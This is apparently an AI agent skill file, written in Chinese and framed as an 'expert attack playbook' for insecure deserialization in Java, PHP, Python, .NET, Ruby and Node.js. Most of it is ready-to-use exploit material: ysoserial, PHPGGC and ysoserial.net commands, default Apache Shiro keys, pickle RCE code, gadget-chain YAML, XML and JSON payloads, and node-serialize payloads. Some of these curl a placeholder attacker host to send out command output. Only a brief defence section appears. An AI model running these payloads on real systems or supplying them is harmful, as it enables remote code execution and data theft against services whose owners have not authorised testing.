---
name: deserialization-insecure
description: >-
  不安全反序列化——Java/PHP/Python 经 ObjectInputStream/unserialize/pickle 反序列化不可信数据，可能导致 RCE/文件访问/提权时用。
category: web
layer: technique
tags: [technique, web, deserialization]
---

# 技能：不安全反序列化 —— 专家攻击剧本

> **AI 加载指令**：涵盖 Java、PHP、Python 的专家级反序列化技术。包括 gadget 链选择、流量指纹识别、工具（ysoserial、PHPGGC）、Shiro/WebLogic/Commons Collections 细节、Phar 反序列化以及 Python pickle 滥用。基础模型常混淆"找到 sink"与"找到可用 gadget 链"。

## 0. 相关路由

- [jndi-injection](../jndi-injection/SKILL.md)：反序列化导致 JNDI lookup 时（如 JDK 8u191 后经 LDAP→反序列化绕过）。
- [unauthorized-access-common-services](../unauthorized-access-common-services/SKILL.md)：反序列化端点是暴露的管理服务（RMI Registry、T3、AJP）时。
- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md)：WAF 拦 BCEL ClassLoader 或 Fastjson `@type` payload 时——Ghost Bits 把每个字节码字节包进低 8 位匹配的 Unicode 字符，生成 WAF 无法指纹识别的 payload。

高级参考（需要时加载 [JAVA_GADGET_CHAINS.md](./JAVA_GADGET_CHAINS.md)）：Java gadget 链版本兼容矩阵（CommonsCollections 1–7、CommonsBeanutils、Spring、仅 JDK、Groovy、Hibernate、ROME、C3P0）、SnakeYAML gadget（ScriptEngineManager/URLClassLoader）及利用 JAR 结构、Hessian/Kryo/Avro/XStream 模式与指纹、.NET ViewState（machineKey、ysoserial.net 伪造、Blacklist3r）、Ruby YAML.load/safe_load 及版本链、检测指纹 magic bytes 表（Java `AC ED`、.NET `AAEAAD`、Python `80 0N`、PHP `O:`、Ruby `04 08`）。

## 1. 流量指纹识别

先判格式再选链。magic bytes 速查：Java `AC ED 00 05`、.NET BinaryFormatter `AAEAAD`、Python pickle `80 0N`、PHP `O:`、Ruby Marshal `04 08`。

| 语言 | 指标 | 查看位置 |
|---|---|---|
| Java | Hex `ac ed 00 05` / Base64 `rO0AB` / `Content-Type: application/x-java-serialized-object` / T3/IIOP 流 | 请求响应体、cookie(`rememberMe`)、隐藏表单、JWT claims、HTTP 头、WebLogic 7001/7002 |
| PHP | `O:NUMBER:"ClassName"` / `a:NUMBER:{` / `phar://` URI | POST 体、cookie、session 文件、用户可控路径的文件操作 |
| Python | Hex `80 03`/`80 04`（协议3/4）/ Base64 blob / 源码 `pickle.loads`/`pickle.load` | 请求二进制、消息队列、API 参数、cookie、Redis 值、代码审计 |
| .NET | Hex `00 01 00 00 00`/Base64 `AAEAAD`（BinaryFormatter）；`FF 01`/`/w`（ViewState）；JSON `$type`；`<ObjectDataProvider>` | 指纹字节、ViewState `__VIEWSTATE`、JSON/XML |
| Ruby | 二进制以 `\x04\x08` 开头 / hex `0408`（Marshal）；YAML `!ruby/object` | 二进制数据、YAML |

## 2. Java —— gadget 链与工具

**ysoserial**（按存在漏洞依赖频率排序）：
```bash
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned" > payload.bin
java -jar ysoserial.jar CommonsCollections1 "id" | base64 -w0
# CommonsCollections1-7 (Commons Collections 3.x/4.x); Spring1,Spring2; Groovy1; Hibernate1;
# JBossInterceptors1; Jdk7u21(JDK 7u21 无额外依赖); URLDNS(仅 DNS 确认，无 RCE，到处可用)
```
**URLDNS 安全确认**：`java -jar ysoserial.jar URLDNS "http://UNIQUE_TOKEN.YOUR-OOB-DOMAIN.interactsh.com" > probe.bin`；也可用 `java -jar ysoserial.jar URLDNS "http://xxx.dnslog.cn"`。collaborator/DNSLog 命中=确认存在反序列化（不触发 RCE），随后升级 RCE 链。

**Commons Collections 经典链**：`org.apache.commons.collections`(3.x) 在 classpath 且调用 `readObject()` 即漏洞；关键类 `InvokerTransformer`→`ChainedTransformer`→`TransformedMap`→反序列化触发 `Runtime.exec()`。

**Apache Shiro rememberMe**（AES-CBC 加密序列化对象，SHIRO-550/CVE-2016-4437）：
```
kPH+bIxk5D2deZiIxcaaaA==          # 最常见默认值
wGJlpLanyXlVB1LUUWolBg==          # 旧版本常见默认值
4AvVhmFLUs0KTA3Kprsdag==
Z3VucwAAAAAAAAAAAAAAAA==
```
流程：检测无效会话返回 `rememberMe=deleteMe` → 生成 ysoserial payload（推荐 CommonsCollections6）→ 已知密钥+随机 IV 做 AES-CBC 加密 → Base64 设为 `rememberMe` cookie → 请求→解密→反序列化→RCE。DNSLog 确认：URLDNS 链→加密→设 cookie→看命中。修复后随机密钥仍可能经 padding oracle 或 SHIRO-721 泄露。

**WebLogic**：T3 协议（7001）直注序列化对象；XMLDecoder（CVE-2017-10271）经 `/wls-wsat/CoordinatorPortType` 的 XML 反序列化；IIOP 替代方案。T3 探测：
```bash
job_start(command="nmap -sV -p 7001 TARGET", name="weblogic-port")   # RAPIER: 后台扫描
# 查找 banner 中 "T3" 或 "WebLogic"
```
**Java RMI Registry**（1099 设计上接受序列化对象）：
```bash
java -cp ysoserial.jar ysoserial.exploit.RMIRegistryExploit TARGET 1099 CommonsCollections1 "id"
# 要求目标 classpath 存在有漏洞库；适用未启用 JEP 290 的 JDK <= 8u111
```
**JDK 版本约束**：<8u121 RMI/LDAP 远程类加载可用；8u121-8u190 RMI `trustURLCodebase=false`、LDAP 仍可用；>=8u191 RMI 与 LDAP 远程类加载均被阻断（绕过：LDAP 返回序列化 gadget 对象而非远程类）。

## 3. PHP —— unserialize 与 PHAR

魔术方法顺序：`__wakeup()`(unserialize 时立即) → `__destruct()`(垃圾回收) → `__toString()`(当字符串用) → `__call()`(不可访问方法)。构造对象使 `__destruct()`/`__wakeup()` 触发文件写入/SQL/命令执行/SSRF。

序列化格式：`O:8:"ClassName":2:{s:4:"prop";s:5:"value";s:4:"cmd";s:2:"id";}`（`O:LENGTH:"CLASS":PROP_COUNT:{PROPERTIES}`）。phpMyAdmin `PMA_Config` 通过 `source` 属性读任意文件：`action=test&configuration=O:10:"PMA_Config":1:{s:6:"source";s:11:"/etc/passwd";}`。

**PHPGGC**（`phpggc -l` 列链）：
```bash
phpggc Laravel/RCE1 system id            # Laravel/RCE1-10
phpggc Symfony/RCE1 system id            # Symfony/RCE1-4
phpggc Guzzle/RCE1 system id             # Monolog/RCE1-2; WordPress/RCE1; Slim/RCE1
phpggc -p phar -o exploit.phar Monolog/RCE1 system id
```
**Phar 反序列化**：Phar 归档包含序列化元数据。对 `phar://` URI 的**任何文件操作都会触发反序列化**——即使从未直接调用 `unserialize()`。攻击流程：上传一个有效文件（例如带 phar polyglot 的 JPEG）→ 触发文件操作 `file_exists("phar://uploads/avatar.jpg")` → PHP 反序列化 phar 元数据 → gadget 链执行。触发函数（部分列表）：`file_exists()` `file_get_contents()` `fopen()` `is_file()` `is_dir()` `copy()` `filesize()` `filetype()` `stat()` `include()` `require()` `getimagesize()`。流程：上传带 phar polyglot 的 JPEG → `file_exists("phar://uploads/avatar.jpg")` → PHP 反序列化元数据→gadget 执行。

**PHP create_function + 反序列化**（`__destruct`/`__wakeup` 用 create_function 时）：`$a = "create_function"; $b = ";}system('id');/*";` lambda 体变 `function(){ ;}system('id');/* }` 闭合注入命令；私有属性需 `\0ClassName\0` 前缀：
```php
O:7:"Noteasy":2:{s:19:"\0Noteasy\0method_name";s:15:"create_function";s:14:"\0Noteasy\0args";s:21:";}system('id');/*";}
O:8:"ClassName":2:{s:13:"\0ClassName\0func";s:15:"create_function";s:12:"\0ClassName\0arg";s:18:";}system('id');/*";}
```

## 4. Python —— Pickle

`pickle.loads()` 反序列化期间调用 `__reduce__()`，可返回可调用对象+参数：
```python
import pickle, os
class Exploit:
    def __reduce__(self):
        return (os.system, ("id",))
payload = pickle.dumps(Exploit())
# 发送给调用 pickle.loads() 的目标
```
`python3 -c "import pickle,os;print(pickle.dumps(type('X',(),{'__reduce__':lambda s:(os.system,('id',))})()).hex())"`。分析操作码：`import pickletools; pickletools.dis(payload)`（查引用危险模块 `os`/`subprocess`/`builtins` 的 GLOBAL）。常见 sink：`pickle.loads(user_data)` `pickle.load(file_handle)` `yaml.load(data)`（未设 SafeLoader 的 PyYAML）`jsonpickle.decode(data)` `shelve.open(path)`。
**绕过 RestrictedUnpickler**：检查白名单是否过宽——`safe_builtins` 含 `eval`/`exec`/`__import__` 仍可利用：
```python
class RestrictedUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module == "builtins" and name in safe_builtins:
            return getattr(builtins, name)
        raise pickle.UnpicklingError(f"forbidden: {module}.{name}")
```

## 5. .NET 反序列化

工具 `ysoserial.net`（`pwntester/ysoserial.net`）：为所有 .NET formatter 生成 payload。指纹见 §1。
```text
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "calc" -o base64
ysoserial.exe -f Json.Net -g ObjectDataProvider -c "calc"
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "calc.exe" -o base64
ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -c "cmd /c whoami > C:\\out.txt" -o base64
ysoserial.exe -g TypeConfuseDelegate -f LosFormatter -c "calc.exe" -o base64
ysoserial.exe -f BinaryFormatter -g WindowsIdentity -c "calc" -o raw
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "whoami" -o base64
```
**BinaryFormatter**（最危险，.NET 5+ 已弃用）：任意类型实例化。**LosFormatter** 包装 BinaryFormatter，同 gadget 有效。**XmlSerializer**：`ObjectDataProvider`+`XamlReader` 链执行命令：
```xml
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:od="http://schemas.microsoft.com/powershell/2004/04" type="System.Windows.Data.ObjectDataProvider">
  <od:MethodName>Start</od:MethodName>
  <od:MethodParameters><sys:String>cmd</sys:String><sys:String>/c calc</sys:String></od:MethodParameters>
  <od:ObjectInstance xsi:type="System.Diagnostics.Process"/>
</root>
```
**NetDataContractSerializer**：类似 BinaryFormatter，XML 含完整类型信息。**JSON.NET**（`$type` 属性支持类型控制→`ObjectDataProvider`+`ExpandedWrapper` 链；TypeNameHandling=`Auto`/`Objects`/`Arrays`/`All` 时漏洞；`TypeNameHandling != None` 时漏洞）：
```json
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList","$values":["cmd","/c calc"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}
```
**ViewState**（ASP.NET，`enableViewStateMac=false` 未受 MAC 保护时）：从 web.config 泄露 machineKey（经 LFI/备份）→ 伪造 ViewState：
```text
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --validationalg="SHA1" --validationkey="KNOWN_KEY"
```
工具 `NotSoSecure/Blacklist3r` 用已知 machineKey 解密/伪造 ViewState。POP gadgets：`ObjectDataProvider`、`ExpandedWrapper`、`AssemblyInstaller.set_Path`、`TypeConfuseDelegate`、`TextFormattingRunProperties`、`PSObject`、`ActivitySurrogateSelectorFromFile`。

## 6. Ruby 反序列化

`Marshal.load` 对不可信数据 → RCE，指纹以 `\x04\x08` 开头（hex `0408`）；`[hex_string].pack("H*")` 得 hex payload：
```ruby
payload = "\x04\x08..." # 需作用域内存在有漏洞的类
Marshal.load(payload)   # 任意代码执行
payload = ["040802"].pack("H*")  # 最小 Marshal 头验证
```
**YAML.load（关键，最常见 sink，等同 eval）**；`YAML.safe_load` 安全（Ruby 2.1+）、`Psych.safe_load` 同安全。Ruby <= 2.7.2 `Gem::Requirement` 链（通过 `!ruby/object` 构造器触发，`git_set: id` / `git_set: sleep 600`）；Ruby 2.x–3.x `Gem::Installer`→`Gem::StubSpecification`→`Kernel#system` 链（更长多步骤）。通用检测：提供可触发 DNS 回调的 YAML。测试类实例化：`YAML.load("--- !ruby/object:Gem::Installer\ni: x")`。
```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  type: :runtime
  specs:
    - !ruby/object:Gem::StubSpecification
      loaded_from: "|id"
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  specs:
    - !ruby/object:Gem::Source
      current_fetch_uri: !ruby/object:URI::Generic
        path: "| id"
--- !ruby/object:Gem::Fetcher
uri: http://BURP_COLLAB/
```
完整 Installer 链（触发 `git_set → Kernel#system`）：
```yaml
--- !ruby/object:Gem::Installer
i: x
!ruby/hash:Gem::SpecFetcher
i: y
!ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
      read: 0
      header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
      socket: &1 !ruby/object:Gem::RequestSet
        sets: !ruby/object:Net::WriteAdapter
          socket: !ruby/module 'Kernel'
          method_id: :system
        git_set: id    # 要执行的命令
      method_id: :resolve
```
工具：`elttam/ruby-deserialization`、`mbechler/ysoserial`（Ruby 变体）、frohoff/ysoserial 的 Ruby fork。

## 7. Node.js 反序列化

**node-serialize**（内部 `eval()`，`_$$ND_FUNC$$_` 标记 + 末尾 `()` 构成 IIFE）：
```javascript
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('COMMAND')}()"}
var payload = '{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\',function(error,stdout,stderr){console.log(stdout)});}()"}';
{"username":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://ATTACKER/?x=$(id|base64)',function(e,o,s){});}()","email":"test@test.com"}
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',function(error,stdout,stderr){console.log(stdout)})}()"}
```
**funcster**（`__js_function` 属性经 `constructor.constructor` 访问 `process`；`funcster.deepDeserialize(userInput)`）：
```javascript
{"__js_function":"function(){return global.process.mainModule.require('child_process').execSync('id').toString()}"}
{"__js_function":"function(){var net=this.constructor.constructor('return require')()('child_process');return net.execSync('id').toString();}"}
{"__js_function":"function(){var net=this.constructor.constructor('return this')().process.mainModule.require('child_process');return net.execSync('id').toString()}()"}
```
**cryo**：与 funcster 类似，序列化支持函数的 JS 对象。

## 8. 检测方法论与防御

判据：找到 sink ≠ 找到可用 gadget 链，必须两者兼备。先识别格式指纹，再匹配对应库的链，最后确认目标 classpath/依赖版本含该 gadget。

```
发现二进制 blob/编码对象？
├── Java(ac ed/rO0AB) → URLDNS 安全确认 → 识别库(错误信息/产品) → 匹配 ysoserial 链
├── PHP(O:N:"...) → 识别框架(Laravel/Symfony/WordPress) → PHPGGC 链 → 查 phar:// 文件操作
├── Python(二进制/base64) → 带 DNS 回调的 pickle payload → 查 PyYAML 不安全加载
└── 不确定 → URLDNS payload(Java)查 DNS / PHP 序列化测试串 / 监控错误信息中的类加载失败
```
防御：Java JEP 290 过滤器、类白名单、避免对不可信数据用 `ObjectInputStream`、改用 JSON/Protobuf；PHP 避免 `unserialize()`、改 `json_decode()`、文件操作阻 `phar://`；Python `pickle` 仅可信数据、外部输入用 `json`、PyYAML 始终 `yaml.safe_load()`。

## 9. 快速参考 —— 关键 payload

```text
java -jar ysoserial.jar URLDNS "http://TOKEN.collab.net"
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned"
phpggc Laravel/RCE1 system "id"
phpggc -p phar -o exploit.phar Monolog/RCE1 system "id"
python3 -c "import pickle,os;print(pickle.dumps(type('X',(),{'__reduce__':lambda s:(os.system,('id',))})()).hex())"
rememberMe=<AES-CBC(key=kPH+bIxk5D2deZiIxcaaaA==, payload=ysoserial_output)>
java -cp ysoserial.jar ysoserial.exploit.RMIRegistryExploit TARGET 1099 CommonsCollections1 "id"
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "calc" -o base64
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',function(error,stdout,stderr){console.log(stdout)})}()"}
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  specs:
    - !ruby/object:Gem::StubSpecification
      loaded_from: "|id"
```
